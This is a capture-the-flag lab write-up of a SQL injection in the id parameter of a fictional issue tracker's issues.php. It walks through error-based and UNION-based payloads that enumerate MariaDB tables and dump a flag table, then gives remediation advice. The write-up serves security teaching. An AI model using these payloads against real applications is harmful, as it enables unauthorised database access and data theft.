# Trace Control Challenge

## Lab Description
Trackboard is a self-hosted issue tracker maintained by a four-person platform team at a mid-size adtech firm in Austin, in use internally since 2019. Following an emergency hotfix cut from an unaligned staging branch before the on-call engineer left for a long weekend, an unauthenticated vulnerability was introduced. The objective is to identify and exploit the flaw before the next scheduled deployment.

## Summary
The Trackboard web application contains a SQL injection vulnerability in the `id` query parameter of the `issues.php` endpoint. Because user-supplied input in the `id` parameter is embedded directly into a database query without parameterisation, an attacker can manipulate the SQL statement to extract arbitrary data from the underlying **MariaDB** database. In this assessment, exploiting this vulnerability allowed full enumeration of database tables and extraction of sensitive administrative flag data.

## Background
SQL injection occurs when untrusted user input is concatenated directly into a database query rather than being passed safely via parameterised queries (prepared statements). When input is treated as executable SQL syntax instead of literal data, an attacker can alter the logic of the query or append additional `SELECT` statements using the `UNION` operator. In Trackboard, the `id` parameter on `issues.php` is interpolated directly into an unquoted numeric context in the `WHERE` clause, while verbose database error messages are simultaneously exposed in the web interface, allowing both error-based and `UNION`-based data extraction.

## Technical Details & Evidence

I started by testing the **Search** functionality for SQL injection to see if user input was being concatenated directly into a backend query. I entered a basic single-quote `UNION` payload into the search bar:

```sql
' UNION SELECT NULL -- -
```

![Initial SQL injection payload in Search page](../images/tc1.png)

Submitting the payload triggered a fatal `PDOException` syntax error (`SQLSTATE[42000]: Syntax error or access violation: 1064 syntax error, unexpected '-' in /var/www/html/search.php:20`), showing that `PDOStatement->execute(Array)` was in use and indicating that `search.php` was using parameterised execution rather than raw string concatenation.

![PDOException syntax error on search.php](../images/tc2.png)

Next, I reviewed the captured traffic in **Burp Suite** to map out other endpoints accepting user-controlled parameters and identified `issues.php` accepting an `id` query parameter.

![Burp Suite sitemap showing requests to issues.php](../images/tc3.png)

To establish a baseline for normal application behaviour, I requested a valid issue record using the `id` parameter (`1`):

```http
GET /issues.php?id=1 HTTP/2
```

![Baseline issue view for id=1 on issues.php](../images/tc4.png)

The page rendered issue `TB-1` (`NPE in guest-checkout when postal code is null`) along with its status, priority, assignee, description, and comments.

To verify whether the `id` parameter on `issues.php` was concatenated directly into an unquoted numeric SQL context, I replaced the integer with a single alphabetic character (`A`):

```sql
A
```

![Testing alphabetic input in id parameter on issues.php](../images/tc5.png)

The application returned a verbose database error (`SQL error: SQLSTATE[42S22]: Column not found: 1054 Unknown column 'A' in 'WHERE'`), confirming that the input was placed directly into the `WHERE` clause without quotes or parameterisation.

With SQL injection confirmed and verbose errors enabled, I attempted error-based extraction using `extractvalue()` to retrieve the database version:

```sql
1 AND extractvalue(1,concat(0x7e,version()))
```

![Extracting MariaDB version via extractvalue error](../images/tc6.png)

The application responded with `SQL error: SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~10.11.19-MariaDB-0+deb12u1'`, confirming the backend database was **MariaDB** version `10.11.19-MariaDB-0+deb12u1`.

I then attempted to enumerate table names using the same `extractvalue()` technique, first testing a subquery without outer parentheses:

```sql
1 AND extractvalue(1,concat(0x7e,SELECT table_name FROM information_schema.tables))
```

And then wrapping the subquery in parentheses inside the `id` parameter:

```sql
id=1 AND extractvalue(1,concat(0x7e,(SELECT table_name FROM information_schema.tables)))
```

![Error response from extractvalue subquery on information_schema.tables](../images/tc7.png)

The database returned `SQL error: SQLSTATE[HY000]: General error: 1105 Only constant XPATH queries are supported`, indicating that `extractvalue()` would not evaluate a subquery directly in this **MariaDB** configuration and that `UNION`-based injection would be more reliable.

To switch to a `UNION`-based approach, I first tested a single `NULL` column to verify the column-count mismatch error:

```sql
id=1 UNION SELECT NULL--
```

![Single-column UNION SELECT cardinality violation error](../images/tc8.png)

As expected, the application returned `SQL error: SQLSTATE[21000]: Cardinality violation: 1222 The used SELECT statements have a different number of columns`.

After incrementing the `NULL` count, I tested eight columns to match the original `SELECT` statement:

```sql
id=1 UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--
```

![Eight-column UNION SELECT returning valid issue page](../images/tc9.png)

The query executed without any SQL error and loaded issue `TB-1` normally, confirming that the original query selects eight columns.

To identify which of the eight columns were reflected in the rendered HTML page, I used a non-existent issue ID (`9999`) so that only the injected row would be displayed, supplying sequential integers `1` through `8`:

```sql
id=9999 UNION SELECT 1,2,3,4,5,6,7,8--
```

![Identifying reflected column positions using integers 1 through 8](../images/tc10.png)

The page rendered `3` in the issue title position, `4` in the description box, `6` and `7` in the status/priority badges, `5` as the assignee (`@5`), and `8` as the opened timestamp, confirming that column `3` is cleanly reflected in the main heading.

Using column `3` to reflect output, I queried `information_schema.tables` filtered to the current database (`database()`) to list all application tables:

```sql
UNION SELECT 1,2,( SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),4,5,6,7,8--
```

![Enumerating database tables in the issue title position](../images/tc11.png)

The injected query returned four tables in the heading: `issues`, `comments`, `projects`, and `admin_flags`.

Targeting the `admin_flags` table, I queried `information_schema.columns` in column `3` to identify its column names:

```sql
UNION SELECT 1,2,( SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='admin_flags'),4,5,6,7,8--
```

![Enumerating columns of the admin_flags table](../images/tc12.png)

The heading displayed `id,flag`, revealing the exact columns storing the flag records.

Finally, I extracted the contents of the `admin_flags` table by concatenating `id` and `flag` in column `3`:

```sql
UNION SELECT 1,2,( SELECT GROUP_CONCAT(id,flag) FROM admin_flags),4,5,6,7,8--
```

![Extracting the flag from admin_flags on issues.php](../images/tc13.png)

The application rendered `1WEBVERSE{...}` (with the flag body redacted in the screenshot) in the issue title position, completing the extraction.

This confirmed that the unparameterised `id` parameter in `issues.php` could be exploited via `UNION`-based SQL injection to enumerate the database schema and retrieve sensitive records from the `admin_flags` table.

## Impact

### Proven in this lab
* **Unauthenticated Database Read Access:** Any user able to reach `issues.php` can inject arbitrary `UNION SELECT` queries via the `id` parameter to read data across the active database.
* **Complete Application Schema Enumeration:** All table names (`issues`, `comments`, `projects`, `admin_flags`) and column structures (`id`, `flag`) in the Trackboard database were enumerated via `information_schema`.
* **Sensitive Administrative Flag Disclosure:** The protected flag record (`1WEBVERSE{...}`) stored in the `admin_flags` table was extracted in full.
* **Database Version & Stack Information Leakage:** Verbose SQL error messages exposed the exact **MariaDB** version (`10.11.19-MariaDB-0+deb12u1`) and query structure, as well as the server filesystem path (`/var/www/html/search.php`) during initial testing.

## Remediation Advice

1. **Use Parameterised Queries (Prepared Statements) for All Database Queries (Root Cause Fix):** Update `issues.php` so that the `id` parameter is bound as a parameter in a prepared statement rather than concatenated directly into the SQL query string. Ensure all database interactions across the application consistently use parameterised queries so user input is always treated strictly as data, never as executable SQL commands.
2. **Enforce Strict Input Validation and Type Casting:** Validate that the `id` parameter on `issues.php` is strictly a positive integer before passing it to the database layer, rejecting any non-numeric input early. *(Note: Input validation is a supplementary defence-in-depth control and must not be implemented in isolation as a substitute for parameterised queries.)*
3. **Disable Verbose Database Error Messages in Production:** Configure the application to log detailed `PDOException` and SQL error messages internally on the server while returning only generic, non-technical error messages to users. *(Note: Suppressing error output is a defence-in-depth measure and does not fix the underlying SQL injection flaw.)*
4. **Apply Least-Privilege Database Permissions:** Restrict the database user account used by the web application so it only has access to the specific tables and operations required for normal functionality, limiting exposure of system metadata or sensitive administrative tables. *(Note: Database privilege separation is a supplementary control and must be paired with parameterised queries.)*